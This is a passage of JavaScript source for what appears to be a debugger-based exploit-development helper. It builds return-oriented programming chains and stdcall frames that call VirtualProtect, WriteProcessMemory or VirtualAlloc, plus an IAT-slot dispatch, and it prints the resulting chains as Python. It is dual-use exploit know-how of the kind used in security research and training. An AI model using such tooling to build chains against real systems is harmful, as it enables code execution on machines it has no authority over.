      const warnings = plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`);
      for (const warning of warnings) {
        warn(warning);
      }
      const rows = plan.steps.map((step) => ({
        Word: step.kind === "gadget" ? `0x${step.address.toString(16).toUpperCase().padStart(8, "0")}` : `0x${(step.value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
        Meaning: step.comment
      }));
      renderRows("ROP Chain", rows);
      setResult({
        command: "rop.chain",
        args: options,
        success: plan.unsatisfied.length === 0,
        findings: [__spreadProps(__spreadValues({}, plan), { python })],
        warnings,
        errors: []
      });
      return toDxResult("ROP Chain", rows);
    };
    const executeRopConstruct = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.construct");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("Value Construction", rows2);
        setResult({ command: "rop.construct", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("Value Construction", rows2);
      }
      const constructStale = staleCorpusGuard("Value Construction", "rop.construct");
      if (constructStale) return constructStale;
      const pointerSize = getPointerSize();
      const register2 = typeof args[0] === "string" ? args[0].toLowerCase() : void 0;
      const value = parseWordArg(args[1], pointerSize);
      const valueHex = value === void 0 ? "?" : hexWord(value, pointerSize);
      const badchars = Array.isArray(parseHexByteList(args[2])) ? parseHexByteList(args[2]) : [];
      const preserve = parseRegisterList(args[3]);
      if (!register2 || value === void 0) {
        const rows2 = [{ Error: 'rop.construct requires register and value, e.g. rop.construct("edx", 0x1000, [0x00])' }];
        renderRows("Value Construction", rows2);
        setResult({ command: "rop.construct", args: { register: register2, value }, success: false, findings: [], warnings: [], errors: ["Missing register or value."] });
        return toDxResult("Value Construction", rows2);
      }
      const recipe = solveValue(currentRopCorpus, register2, value, badchars, preserve, buildStableAddressPredicate(), pointerSize);
      if (!recipe) {
        const preserveNote = preserve.length > 0 ? ` while preserving ${preserve.join(", ")}` : "";
        const rows2 = [{ Error: `No arithmetic construction found for ${register2} = ${valueHex}${preserveNote}` }];
        renderRows("Value Construction", rows2);
        setResult({ command: "rop.construct", args: { register: register2, value: valueHex, badchars, preserve }, success: false, findings: [], warnings: [], errors: [`No recipe found for ${register2} = ${valueHex}${preserveNote}`] });
        return toDxResult("Value Construction", rows2);
      }
      recipe.steps = fixRetImmPadding(recipe.steps);
      section(`Value Construction: ${register2} = ${valueHex}`);
      info(`Recipe: ${recipe.recipe} | Stack: ${recipe.stackBytes} bytes${recipe.scratchRegister ? ` | Scratch: ${recipe.scratchRegister}` : ""} | Clobbers: ${recipe.clobbers.join(", ")}`);
      const collateral = recipe.clobbers.filter((r) => r !== register2 && r !== recipe.scratchRegister);
      if (collateral.length > 0) {
        warn(`Side effect: this recipe also changes ${collateral.join(", ")} (harmless unless you need ${collateral.length > 1 ? "them" : "it"} preserved). To keep a register live, pass it as the 4th arg, e.g. rop.construct("${register2}", ..., "<badchars>", "${collateral[0]}").`);
      }
      const python = formatChainPython({ steps: recipe.steps }, getPointerSize());
      for (const line of python) {
        print(line);
      }
      const rows = recipe.steps.map((step) => {
        var _a;
        return {
          Type: step.kind,
          Value: step.address !== void 0 ? hexWord(step.address, pointerSize) : step.valueBig !== void 0 ? hexWord(step.valueBig, pointerSize) : step.value !== void 0 ? hexWord(step.value, pointerSize) : (_a = step.placeholder) != null ? _a : "",
          Meaning: step.comment
        };
      });
      renderRows("Value Construction", rows);
      setResult({
        command: "rop.construct",
        args: { register: register2, value: valueHex, badchars },
        success: true,
        findings: [{ recipe: recipe.recipe, steps: recipe.steps, scratchRegister: recipe.scratchRegister, stackBytes: recipe.stackBytes, clobbers: recipe.clobbers }],
        warnings: [],
        errors: []
      });
      return toDxResult("Value Construction", rows);
    };
    const executeRopSetup = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.setup");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("Register Setup", rows2);
        setResult({ command: "rop.setup", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("Register Setup", rows2);
      }
      const setupStale = staleCorpusGuard("Register Setup", "rop.setup");
      if (setupStale) return setupStale;
      if (getPointerSize() === 8) {
        const msg = "rop.setup (multi-register packing) is x86-only. On x64, run rop.plan and then rop.synthesize, which loads RCX/RDX/R8/R9 and reserves the shadow space. For a single 64-bit register, use rop.construct.";
        const rows2 = [{ Error: msg }];
        renderRows("Register Setup", rows2);
        setResult({ command: "rop.setup", args: {}, success: false, findings: [], warnings: [], errors: [msg] });
        return toDxResult("Register Setup", rows2);
      }
      const targets = parseRegisterTargets(args[0]);
      const badchars = Array.isArray(parseHexByteList(args[1])) ? parseHexByteList(args[1]) : [];
      if (Object.keys(targets).length === 0) {
        const rows2 = [{ Error: 'rop.setup requires register=value pairs, e.g. rop.setup("edi=0x10001000 ebx=0x40", "00 0A 0D")' }];
        renderRows("Register Setup", rows2);
        setResult({ command: "rop.setup", args: {}, success: false, findings: [], warnings: [], errors: ["No target registers."] });
        return toDxResult("Register Setup", rows2);
      }
      const plan = planRegisterSetupPacking(currentRopCorpus, targets, badchars, buildStableAddressPredicate());
      section(`Register Setup: ${Object.keys(targets).join(", ")}`);
      info(`Set ${plan.ordered.length}/${Object.keys(targets).length} register(s) | Stack: ${plan.stackBytes} bytes | Order: ${plan.ordered.join(" -> ") || "n/a"}`);
      if (plan.steps.length > 0) {
        const python = formatChainPython({ steps: plan.steps }, getPointerSize());
        for (const line of python) print(line);
      }
      if (!plan.success) {
        warn("Some registers could not be set without clobbering a finalized one:");
        for (const item of plan.unresolved) warn(`  ${item.register}: ${item.reason}`);
      }
      const rows = plan.steps.map((step) => {
        var _a;
        return {
          Type: step.kind,
          Value: step.address !== void 0 ? hex32(step.address) : step.value !== void 0 ? hex32(step.value) : (_a = step.placeholder) != null ? _a : "",
          Meaning: step.comment
        };
      });
      if (rows.length === 0) rows.push({ Type: "none", Value: "", Meaning: "no gadgets selected" });
      renderRows("Register Setup", rows);
      setResult({
        command: "rop.setup",
        args: { targets, badchars },
        success: plan.success,
        findings: [{ ordered: plan.ordered, unresolved: plan.unresolved, steps: plan.steps, stackBytes: plan.stackBytes }],
        warnings: plan.unresolved.map((item) => `${item.register}: ${item.reason}`),
        errors: []
      });
      return toDxResult("Register Setup", rows);
    };
    const executeRopChainVp = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.chain_vp");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP VirtualProtect Chain", rows2);
        setResult({ command: "rop.chain_vp", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP VirtualProtect Chain", rows2);
      }
      const chainVpStale = staleCorpusGuard("ROP VirtualProtect Chain", "rop.chain_vp");
      if (chainVpStale) return chainVpStale;
      const options = isPlainObject(args[0]) ? args[0] : {
        virtualProtect: args[0],
        retGadget: args[1],
        returnAddress: args[2],
        lpAddress: args[3],
        dwSize: args[4],
        writable: args[5],
        flNewProtect: args[6],
        mode: args[7],
        badchars: args[8]
      };
      const params = {
        virtualProtect: options.virtualProtect !== void 0 ? Number(options.virtualProtect) : void 0,
        retGadget: options.retGadget !== void 0 ? Number(options.retGadget) : void 0,
        returnAddress: options.returnAddress !== void 0 ? Number(options.returnAddress) : void 0,
        lpAddress: options.lpAddress !== void 0 ? Number(options.lpAddress) : void 0,
        dwSize: options.dwSize !== void 0 ? Number(options.dwSize) : void 0,
        writable: options.writable !== void 0 ? Number(options.writable) : void 0,
        flNewProtect: options.flNewProtect !== void 0 ? Number(options.flNewProtect) : void 0,
        mode: options.mode === "direct" ? "direct" : "ret-slide",
        badchars: Array.isArray(parseHexByteList(options.badchars)) ? parseHexByteList(options.badchars) : void 0
      };
      const plan = planVirtualProtect(currentRopCorpus, params, planRegisterSetupPacking, buildStableAddressPredicate());
      const python = formatChainPython(plan, getPointerSize());
      const sectionLabel = plan.hasPushad ? "ROP Chain \u2014 VirtualProtect (PUSHAD)" : "ROP Register Setup \u2014 VirtualProtect (PUSHAD missing)";
      section(sectionLabel);
      if (!plan.hasPushad) {
        warn("pushad ; ret gadget not found \u2014 output is a partial register-setup sketch, not an executable chain. Use frame_vp for a flat stdcall frame instead.");
      }
      info(`Mode: ${plan.mode} | Resolved gadgets: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
      if (plan.placeholders.length > 0) {
        info(`Define before use: ${plan.placeholders.join(", ")} (e.g. VIRTUALPROTECT via sc.iat_find("VirtualProtect"))`);
      }
      for (const line of python) {
        print(line);
      }
      const warnings = [...plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`), ...plan.constraints];
      for (const warning of warnings) {
        warn(warning);
      }
      const rows = plan.steps.map((step) => {
        var _a;
        return {
          Word: step.kind === "gadget" ? `0x${step.address.toString(16).toUpperCase().padStart(8, "0")}` : (_a = step.placeholder) != null ? _a : `0x${(step.value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
          Meaning: step.comment
        };
      });
      renderRows(sectionLabel, rows);
      setResult({
        command: "rop.chain_vp",
        args: options,
        success: plan.hasPushad && plan.unsatisfied.length === 0,
        findings: [__spreadProps(__spreadValues({}, plan), { python })],
        warnings,
        errors: []
      });
      return toDxResult(sectionLabel, rows);
    };
    const executeRopChainWpm = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.chain_wpm");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP WriteProcessMemory Chain", rows2);
        setResult({ command: "rop.chain_wpm", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP WriteProcessMemory Chain", rows2);
      }
      const chainWpmStale = staleCorpusGuard("ROP WriteProcessMemory Chain", "rop.chain_wpm");
      if (chainWpmStale) return chainWpmStale;
      const options = isPlainObject(args[0]) ? args[0] : {
        writeProcessMemory: args[0],
        returnAddress: args[1],
        lpBuffer: args[2],
        nSize: args[3],
        writable: args[4],
        badchars: args[5]
      };
      const params = {
        writeProcessMemory: options.writeProcessMemory !== void 0 ? Number(options.writeProcessMemory) : void 0,
        returnAddress: options.returnAddress !== void 0 ? Number(options.returnAddress) : void 0,
        lpBuffer: options.lpBuffer !== void 0 ? Number(options.lpBuffer) : void 0,
        nSize: options.nSize !== void 0 ? Number(options.nSize) : void 0,
        writable: options.writable !== void 0 ? Number(options.writable) : void 0,
        badchars: Array.isArray(parseHexByteList(options.badchars)) ? parseHexByteList(options.badchars) : void 0
      };
      const plan = planWriteProcessMemory(currentRopCorpus, params, planRegisterSetupPacking, buildStableAddressPredicate());
      const python = formatChainPython(plan, getPointerSize());
      const sectionLabel = plan.hasPushad ? "ROP Chain \u2014 WriteProcessMemory (PUSHAD)" : "ROP Register Setup \u2014 WriteProcessMemory (PUSHAD missing)";
      section(sectionLabel);
      if (!plan.hasPushad) {
        warn("pushad ; ret gadget not found \u2014 output is a partial register-setup sketch, not an executable chain. Use frame_wpm for a flat stdcall frame instead.");
      }
      info(`Mode: ${plan.mode} | Resolved gadgets: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
      if (plan.placeholders.length > 0) {
        info(`Define before use: ${plan.placeholders.join(", ")}`);
      }
      for (const line of python) {
        print(line);
      }
      const warnings = [...plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`), ...plan.constraints];
      for (const warning of warnings) {
        warn(warning);
      }
      const rows = plan.steps.map((step) => {
        var _a;
        return {
          Word: step.kind === "gadget" ? `0x${step.address.toString(16).toUpperCase().padStart(8, "0")}` : (_a = step.placeholder) != null ? _a : `0x${(step.value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
          Meaning: step.comment
        };
      });
      renderRows(sectionLabel, rows);
      setResult({
        command: "rop.chain_wpm",
        args: options,
        success: plan.hasPushad && plan.unsatisfied.length === 0,
        findings: [__spreadProps(__spreadValues({}, plan), { python })],
        warnings,
        errors: []
      });
      return toDxResult(sectionLabel, rows);
    };
    const executeRopChainVa = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.chain_va");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP VirtualAlloc Chain", rows2);
        setResult({ command: "rop.chain_va", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP VirtualAlloc Chain", rows2);
      }
      const chainVaStale = staleCorpusGuard("ROP VirtualAlloc Chain", "rop.chain_va");
      if (chainVaStale) return chainVaStale;
      const options = isPlainObject(args[0]) ? args[0] : {
        virtualAlloc: args[0],
        returnAddress: args[1],
        lpAddress: args[2],
        flAllocationType: args[3],
        flProtect: args[4],
        badchars: args[5]
      };
      const params = {
        virtualAlloc: options.virtualAlloc !== void 0 ? Number(options.virtualAlloc) : void 0,
        returnAddress: options.returnAddress !== void 0 ? Number(options.returnAddress) : void 0,
        lpAddress: options.lpAddress !== void 0 ? Number(options.lpAddress) : void 0,
        flAllocationType: options.flAllocationType !== void 0 ? Number(options.flAllocationType) : void 0,
        flProtect: options.flProtect !== void 0 ? Number(options.flProtect) : void 0,
        badchars: Array.isArray(parseHexByteList(options.badchars)) ? parseHexByteList(options.badchars) : void 0
      };
      const plan = planVirtualAlloc(currentRopCorpus, params, planRegisterSetupPacking, buildStableAddressPredicate());
      const python = formatChainPython(plan, getPointerSize());
      const sectionLabel = plan.hasPushad ? "ROP Chain \u2014 VirtualAlloc (PUSHAD)" : "ROP Register Setup \u2014 VirtualAlloc (PUSHAD missing)";
      section(sectionLabel);
      if (!plan.hasPushad) {
        warn("pushad ; ret gadget not found \u2014 output is a partial register-setup sketch, not an executable chain. Use frame_va for a flat stdcall frame instead.");
      }
      info(`Mode: ${plan.mode} | Resolved gadgets: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
      if (plan.placeholders.length > 0) {
        info(`Define before use: ${plan.placeholders.join(", ")}`);
      }
      for (const line of python) {
        print(line);
      }
      const warnings = [...plan.unsatisfied.map((entry) => `${entry.register}: ${entry.reason}`), ...plan.constraints];
      for (const warning of warnings) {
        warn(warning);
      }
      const rows = plan.steps.map((step) => {
        var _a;
        return {
          Word: step.kind === "gadget" ? `0x${step.address.toString(16).toUpperCase().padStart(8, "0")}` : (_a = step.placeholder) != null ? _a : `0x${(step.value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
          Meaning: step.comment
        };
      });
      renderRows(sectionLabel, rows);
      setResult({
        command: "rop.chain_va",
        args: options,
        success: plan.hasPushad && plan.unsatisfied.length === 0,
        findings: [__spreadProps(__spreadValues({}, plan), { python })],
        warnings,
        errors: []
      });
      return toDxResult(sectionLabel, rows);
    };
    const executeRopFrameVp = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.frame_vp");
      }
      const options = isPlainObject(args[0]) ? args[0] : {
        virtualProtect: args[0],
        returnAddress: args[1],
        lpAddress: args[2],
        dwSize: args[3],
        flNewProtect: args[4],
        writable: args[5],
        badchars: parseHexByteList(args[6])
      };
      const params = {
        virtualProtect: options.virtualProtect !== void 0 ? Number(options.virtualProtect) : void 0,
        returnAddress: options.returnAddress !== void 0 ? Number(options.returnAddress) : void 0,
        lpAddress: options.lpAddress !== void 0 ? Number(options.lpAddress) : void 0,
        dwSize: options.dwSize !== void 0 ? Number(options.dwSize) : void 0,
        flNewProtect: options.flNewProtect !== void 0 ? Number(options.flNewProtect) : void 0,
        writable: options.writable !== void 0 ? Number(options.writable) : void 0,
        badchars: parseBadcharsOption(options.badchars)
      };
      return renderFlatFrame("rop.frame_vp", "ROP Frame \u2014 VirtualProtect (stdcall)", options, planVirtualProtectFrame(params));
    };
    const executeRopFrameWpm = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.frame_wpm");
      }
      const options = isPlainObject(args[0]) ? args[0] : {
        writeProcessMemory: args[0],
        returnAddress: args[1],
        hProcess: args[2],
        lpBaseAddress: args[3],
        lpBuffer: args[4],
        nSize: args[5],
        writable: args[6],
        badchars: parseHexByteList(args[7])
      };
      const params = {
        writeProcessMemory: options.writeProcessMemory !== void 0 ? Number(options.writeProcessMemory) : void 0,
        returnAddress: options.returnAddress !== void 0 ? Number(options.returnAddress) : void 0,
        hProcess: options.hProcess !== void 0 ? Number(options.hProcess) : void 0,
        lpBaseAddress: options.lpBaseAddress !== void 0 ? Number(options.lpBaseAddress) : void 0,
        lpBuffer: options.lpBuffer !== void 0 ? Number(options.lpBuffer) : void 0,
        nSize: options.nSize !== void 0 ? Number(options.nSize) : void 0,
        writable: options.writable !== void 0 ? Number(options.writable) : void 0,
        badchars: parseBadcharsOption(options.badchars)
      };
      return renderFlatFrame("rop.frame_wpm", "ROP Frame \u2014 WriteProcessMemory (stdcall)", options, planWriteProcessMemoryFrame(params));
    };
    const executeRopFrameVa = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.frame_va");
      }
      const options = isPlainObject(args[0]) ? args[0] : {
        virtualAlloc: args[0],
        returnAddress: args[1],
        lpAddress: args[2],
        dwSize: args[3],
        flAllocationType: args[4],
        flProtect: args[5],
        badchars: parseHexByteList(args[6])
      };
      const params = {
        virtualAlloc: options.virtualAlloc !== void 0 ? Number(options.virtualAlloc) : void 0,
        returnAddress: options.returnAddress !== void 0 ? Number(options.returnAddress) : void 0,
        lpAddress: options.lpAddress !== void 0 ? Number(options.lpAddress) : void 0,
        dwSize: options.dwSize !== void 0 ? Number(options.dwSize) : void 0,
        flAllocationType: options.flAllocationType !== void 0 ? Number(options.flAllocationType) : void 0,
        flProtect: options.flProtect !== void 0 ? Number(options.flProtect) : void 0,
        badchars: parseBadcharsOption(options.badchars)
      };
      return renderFlatFrame("rop.frame_va", "ROP Frame \u2014 VirtualAlloc (stdcall)", options, planVirtualAllocFrame(params));
    };
    const parseFrameWordToken = (token) => {
      const t = token.trim();
      const deref = /^\[\s*(0x)?([0-9a-fA-F]+)\s*\]$/.exec(t);
      if (deref) return { derefSlot: parseInt(deref[2], 16) >>> 0, comment: `*0x${deref[2]}` };
      if (/^0x[0-9a-fA-F]+$/.test(t)) return { value: parseInt(t, 16) >>> 0, comment: t };
      if (/^[0-9]+$/.test(t)) return { value: Number(t) >>> 0, comment: t };
      if (/^[0-9a-fA-F]+$/.test(t)) {
        return { value: parseInt(t, 16) >>> 0, comment: `0x${t} (assumed hex \u2014 no 0x prefix)`, assumedHex: true };
      }
      return { placeholder: t.toUpperCase(), comment: t };
    };
    const executeRopFrameWrite = (...args) => {
      var _a;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.frame_write");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Write Frame", rows2);
        setResult({ command: "rop.frame_write", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP Write Frame", rows2);
      }
      const stale = staleCorpusGuard("ROP Write Frame", "rop.frame_write");
      if (stale) return stale;
      const bufToken = typeof args[0] === "string" ? args[0].trim() : void 0;
      const wordsSpec = typeof args[1] === "string" ? args[1] : void 0;
      const badchars = Array.isArray(parseHexByteList(args[2])) ? parseHexByteList(args[2]) : [];
      const words2 = (wordsSpec != null ? wordsSpec : "").split(/[\s,]+/).filter((w) => w.length > 0).map(parseFrameWordToken);
      if (!bufToken || words2.length === 0) {
        const rows2 = [{ Error: 'rop.frame_write requires a buffer and ordered frame words, e.g. rop.frame_write("BUF", "VIRTUALALLOC POST_CALL 0x0 0x1000 0x3000 0x40", "00 0A 0D")' }];
        renderRows("ROP Write Frame", rows2);
        setResult({ command: "rop.frame_write", args: {}, success: false, findings: [], warnings: [], errors: ["Missing buffer or frame words."] });
        return toDxResult("ROP Write Frame", rows2);
      }
      const buf = /^0x[0-9a-fA-F]+$/.test(bufToken) ? { value: parseInt(bufToken, 16) >>> 0 } : { placeholder: bufToken.toUpperCase() };
      const plan = planWriteFrame(currentRopCorpus, buf, words2, badchars, buildStableAddressPredicate());
      section("ROP Write Frame (no PUSHAD)");
      for (const w of words2) {
        if (w.assumedHex) warn(`Frame word "${w.comment.split(" ")[0]}" had no 0x prefix \u2014 assumed hex ${hex32(BigInt(w.value))}. Add 0x to be explicit.`);
      }
      if (plan.success) {
        const g = plan.gadgets;
        info(`Store: ${g.store !== void 0 ? hex32(g.store) : "?"} | Advance: ${g.advance !== void 0 ? hex32(g.advance) : "n/a"} | Pivot: ${g.pivot !== void 0 ? hex32(g.pivot) : "?"} | Stack: ${plan.stackBytes} bytes`);
        if (plan.placeholders.length > 0) info(`Define before use: ${plan.placeholders.join(", ")}`);
        info("Frame layout (built in BUF, then ESP pivots onto it):");
        words2.forEach((w, i) => {
          var _a2;
          const shown = w.derefSlot !== void 0 ? `*${hex32(w.derefSlot)}` : (_a2 = w.placeholder) != null ? _a2 : hex32(w.value);
          print(`  BUF+0x${(i * 4).toString(16).padStart(2, "0")} = ${shown}  (${i === 0 ? "API (ret dispatches here)" : i === 1 ? "post-call target \u2014 MUST be executable" : `arg${i - 1}`})`);
        });
        const python = formatChainPython({ steps: plan.steps }, getPointerSize());
        for (const line of python) print(line);
      }
      for (const u of plan.unsatisfied) warn(u);
      if (!plan.success && plan.unsatisfied.length === 0) warn("No frame produced.");
      const rows = plan.steps.map((step) => {
        var _a2;
        return {
          Type: step.kind,
          Value: step.address !== void 0 ? hex32(step.address) : step.value !== void 0 ? hex32(step.value) : (_a2 = step.placeholder) != null ? _a2 : "",
          Meaning: step.comment
        };
      });
      if (rows.length === 0) rows.push({ Type: "none", Value: "", Meaning: (_a = plan.unsatisfied[0]) != null ? _a : "no frame" });
      renderRows("ROP Write Frame", rows);
      setResult({
        command: "rop.frame_write",
        args: { buf: bufToken, words: words2.length, badchars },
        success: plan.success,
        findings: [{ steps: plan.steps, gadgets: plan.gadgets, placeholders: plan.placeholders }],
        warnings: plan.unsatisfied,
        errors: []
      });
      return toDxResult("ROP Write Frame", rows);
    };
    const executeRopSlotCall = (...args) => {
      var _a, _b, _c;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.slot_call");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Slot Call", rows2);
        setResult({ command: "rop.slot_call", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP Slot Call", rows2);
      }
      const stale = staleCorpusGuard("ROP Slot Call", "rop.slot_call");
      if (stale) return stale;
      const bufToken = typeof args[0] === "string" ? args[0].trim() : void 0;
      const slotToken = typeof args[1] === "string" ? args[1].trim() : void 0;
      const frameSpec = typeof args[2] === "string" ? args[2] : void 0;
      const badchars = Array.isArray(parseHexByteList(args[3])) ? parseHexByteList(args[3]) : [];
      const entrySkew = args[4] !== void 0 ? Number(args[4]) : 0;
      if (!Number.isFinite(entrySkew) || entrySkew < 0 || entrySkew % 4 !== 0) {
        const rows2 = [{ Error: `entrySkew must be a non-negative multiple of 4 (bytes the vuln's ret adds to ESP; e.g. 4 for 'ret 4'). Got: ${String(args[4])}` }];
        renderRows("ROP Slot Call", rows2);
        setResult({ command: "rop.slot_call", args: {}, success: false, findings: [], warnings: [], errors: ["Invalid entrySkew."] });
        return toDxResult("ROP Slot Call", rows2);
      }
      const slot = slotToken && /^(0x)?[0-9a-fA-F]+$/.test(slotToken) ? parseInt(slotToken, 16) >>> 0 : void 0;
      const frame = (frameSpec != null ? frameSpec : "").split(/[\s,]+/).filter((w) => w.length > 0).map(parseFrameWordToken);
      if (!bufToken || slot === void 0 || frame.length === 0) {
        const rows2 = [{ Error: 'rop.slot_call requires a buffer, an IAT slot, and a frame (retaddr + args), e.g. rop.slot_call("0x00420000", "0x1005D060", "SHELLCODE SHELLCODE 0x1000 0x1000 0x40", "00 0A 0D")' }];
        renderRows("ROP Slot Call", rows2);
        setResult({ command: "rop.slot_call", args: {}, success: false, findings: [], warnings: [], errors: ["Missing buffer, slot, or frame words."] });
        return toDxResult("ROP Slot Call", rows2);
      }
      const buf = /^0x[0-9a-fA-F]+$/.test(bufToken) ? { value: parseInt(bufToken, 16) >>> 0 } : { placeholder: bufToken.toUpperCase() };
      const plan = planSlotDispatch(currentRopCorpus, buf, slot, frame, badchars, buildStableAddressPredicate(), entrySkew);
      section("ROP Slot Call (deref IAT slot + jmp <reg> dispatch)");
      if (entrySkew > 0) info(`Entry skew: ${entrySkew} bytes (vuln ret ${entrySkew}) -> ${entrySkew / 4} filler dword(s) after the entry gadget.`);
      for (const w of frame) {
        if (w.assumedHex) warn(`Frame word "${w.comment.split(" ")[0]}" had no 0x prefix \u2014 assumed hex ${hex32(BigInt(w.value))}. Add 0x to be explicit.`);
      }
      if (plan.success) {
        const d = plan.dispatch;
        const pr = (_a = d.ptrReg) != null ? _a : "reg";
        const vr = (_b = d.valReg) != null ? _b : "reg";
        info(`Deref preamble: pop ${pr} ${d.popPtr !== void 0 ? hex32(d.popPtr) : "?"} -> [${hex32(BigInt(d.slot))}] via mov ${vr},[${pr}] ${d.deref !== void 0 ? hex32(d.deref) : "?"} -> jmp ${vr} ${d.jmp !== void 0 ? hex32(d.jmp) : "?"}`);
        if (d.unstable.length > 0) warn(`Preamble gadget(s) at a NON-stable address (will break if the module relocates): ${d.unstable.join(", ")}`);
        info(`Stack: ${plan.stackBytes} bytes${plan.placeholders.length > 0 ? ` | Define before use: ${plan.placeholders.join(", ")}` : ""}`);
        info("Frame layout (built in BUF, then ESP pivots onto it):");
        print(`  BUF+0x00 = ${hex32(BigInt(Number(d.popPtr)))}  (pop ${pr} ; ret)`);
        print(`  BUF+0x04 = ${hex32(BigInt(d.slot))}  (IAT slot -> popped into ${pr})`);
        print(`  BUF+0x08 = ${hex32(BigInt(Number(d.deref)))}  (mov ${vr},[${pr}] ; ret -> ${vr} = live API)`);
        print(`  BUF+0x0c = ${hex32(BigInt(Number(d.jmp)))}  (jmp ${vr} -> dispatch)`);
        frame.forEach((w, i) => {
          var _a2;
          const shown = w.derefSlot !== void 0 ? `*${hex32(w.derefSlot)}` : (_a2 = w.placeholder) != null ? _a2 : hex32(w.value);
          const role = i === 0 ? "API return target \u2014 MUST be executable" : `arg${i}`;
          print(`  BUF+0x${((i + 4) * 4).toString(16).padStart(2, "0")} = ${shown}  (${role})`);
        });
        const python = formatChainPython({ steps: plan.steps }, getPointerSize());
        for (const line of python) print(line);
      }
      for (const u of plan.unsatisfied) warn(u);
      if (!plan.success && plan.unsatisfied.length === 0) warn("No chain produced.");
      const rows = plan.steps.map((step) => {
        var _a2;
        return {
          Type: step.kind,
          Value: step.address !== void 0 ? hex32(step.address) : step.value !== void 0 ? hex32(step.value) : (_a2 = step.placeholder) != null ? _a2 : "",
          Meaning: step.comment
        };
      });
      if (rows.length === 0) rows.push({ Type: "none", Value: "", Meaning: (_c = plan.unsatisfied[0]) != null ? _c : "no chain" });
      renderRows("ROP Slot Call", rows);
      setResult({
        command: "rop.slot_call",
        args: { buf: bufToken, slot: hex32(BigInt(slot)), frame: frame.length, badchars },
        success: plan.success,
        findings: [{ steps: plan.steps, dispatch: plan.dispatch, placeholders: plan.placeholders }],
        warnings: [...plan.unsatisfied, ...plan.dispatch.unstable.map((u) => `non-stable preamble gadget: ${u}`)],
        errors: []
      });
      return toDxResult("ROP Slot Call", rows);
    };
    const executeRopApiPlan = (...args) => {
      var _a;
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.api_plan");
      const target = typeof args[0] === "string" ? args[0].trim() : "";
      const badchars = parseBadcharsOption(args[1]);
      if (!target) {
        const rows2 = [{ Error: 'rop.api_plan requires an API name, e.g. rop.api_plan("KERNEL32!WriteProcessMemory", "00 0A 0D")' }];
        renderRows("ROP API Resolution Planner", rows2);
        setResult({ command: "rop.api_plan", args: {}, success: false, findings: [], warnings: [], errors: ["Missing target API."] });
        return toDxResult("ROP API Resolution Planner", rows2);
      }
      const snapshot = sc.api_plan(target, badchars);
      if (snapshot.error || !snapshot.target || !snapshot.targetIdentity) {
        const message = (_a = snapshot.error) != null ? _a : "No target export was resolved.";
        const rows2 = [{ Error: message }];
        renderRows("ROP API Resolution Planner", rows2);
        setResult({ command: "rop.api_plan", args: { target, badchars }, success: false, findings: [snapshot], warnings: [], errors: [message] });
        return toDxResult("ROP API Resolution Planner", rows2);
      }
      const identity = snapshot.targetIdentity;
      section("ROP API Resolution Planner (Phase 1 \u2014 discovery only)");
      info(`Target: ${snapshot.target.module}!${snapshot.target.symbol} @ ${hex32(snapshot.target.address)} (RVA 0x${snapshot.target.exportRva.toString(16).toUpperCase()})`);
      info(`Observed module: ${identity.name} base ${hex32(identity.base)} image base ${hex32(identity.imageBase)} size 0x${identity.sizeOfImage.toString(16).toUpperCase()} timestamp 0x${identity.timeDateStamp.toString(16).toUpperCase()} hash ${identity.hash}`);
      info(`Snapshot provenance: stopped-debugger reads; target path ${identity.path || "<unknown>"}`);
      info(`Badchars: ${badchars.length > 0 ? badchars.map((b) => b.toString(16).padStart(2, "0").toUpperCase()).join(" ") : "none specified"}`);
      const rows = snapshot.candidates.map((candidate) => {
        var _a2, _b;
        return {
          Strategy: candidate.strategy,
          State: candidate.state,
          Owner: candidate.ownerModule,
          Slot: hex32(candidate.slot),
          Pointer: hex32(candidate.pointer),
